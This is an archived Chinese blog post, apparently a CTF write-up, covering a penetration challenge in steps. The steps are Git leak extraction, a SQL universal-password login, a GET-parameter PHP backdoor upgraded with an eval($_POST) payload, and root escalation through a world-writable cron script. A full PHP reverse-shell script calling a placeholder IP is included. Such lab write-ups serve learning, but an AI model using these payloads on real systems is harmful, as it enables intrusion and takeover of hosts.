---
title: ccb_isw_Web-Git
author: fffffilm
blog_name: fffffilm's learning
blog_url: http://fffffilm.top/
source_url: http://fffffilm.top/2025/03/25/ISW
published_at: '2025-03-25'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- web
summary: enjoy learning
license: 版权归原作者所有
content_hash: sha256:e0b28ff4d257afae04d81f75a5ef1daffd2ce87b69164dafa0a3361161618e64
---

> **原文标题**：ccb_isw_Web-Git
> **作者 / 博客**：fffffilm（[fffffilm's learning](http://fffffilm.top/)）
> **原文链接**：<http://fffffilm.top/2025/03/25/ISW>
> **发布日期**：2025-03-25 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

ccb半决赛（本文首发于先知社区

这个渗透拿了三个一血，就是最后root的flag没找到有点遗憾。

## Web-Git

### flag1

扫描WEB目录发现存在Git泄露（这里是队友扫的，我这图是拿的我后面扫的截图，所以时间对不上。

![image.png](./images/01.webp)

使用[gakki429/Git_Extract](https://github.com/gakki429/Git_Extract)拉取泄露代码。

![image-20250316140901230](./images/02.webp)

读取到flag，全场一血捏。

![image-20250316140924328](./images/03.webp)

### flag4

一开始sql万能密码登录了后台，但是什么功能都没有。从后台头像路径，发现同路径下有一个php文件。

发现存在后门，参数a当时随便试两个就对了。

![image.png](./images/04.webp)

但是这个马是get传参的，蚁剑直接连连不了。可以?a=eval($_POST[a]);这样就可以连接了。

![image.png](./images/05.webp)

拿到flag4

![image.png](./images/06.webp)

### flag3

数据库账号密码在web目录里面可以翻到。但是不能从外面直接连。必须localhost才能连接，挂上socks代理之后可以用localhost为ip来登录数据库，或者在蚁剑里面连接数据库。本来想用udf提权的，但是报错了。

![image.png](./images/07.webp)

在数据库里面翻到ryan密码，然后su ryan登录，读取mail即可(这里要注意，如果想用su登录用户的话必须要拿一个有tty的shell，我是用Venom自带的shell)

![image.png](./images/08.webp)

读取邮件

![image-20250316143827017](./images/09.webp)

![image-20250316143920966](./images/10.webp)

### flag5

传一个pspy64上去监控一下进程，发现root用户每三分钟执行一次del.py。

![image.png](./images/11.webp)

并且del.py是777权限，所以我们直接利用python执行命令就是了。比如改成php a.php来弹个root的shell出来。或者写passwd，上线C2等等，方法有很多。

a.php内容

```php
<?php
$ip='IP';
$port='PORT';
$sock = fsockopen($ip, $port);
$descriptorspec = array(
  0 => $sock,
  1 => $sock,
  2 => $sock
);
$process = proc_open('/bin/sh', $descriptorspec, $pipes);
proc_close($process);
```

据说root目录下的aim.jpg就是flag5。可惜当时没拿下来看。

![img](./images/12.webp)
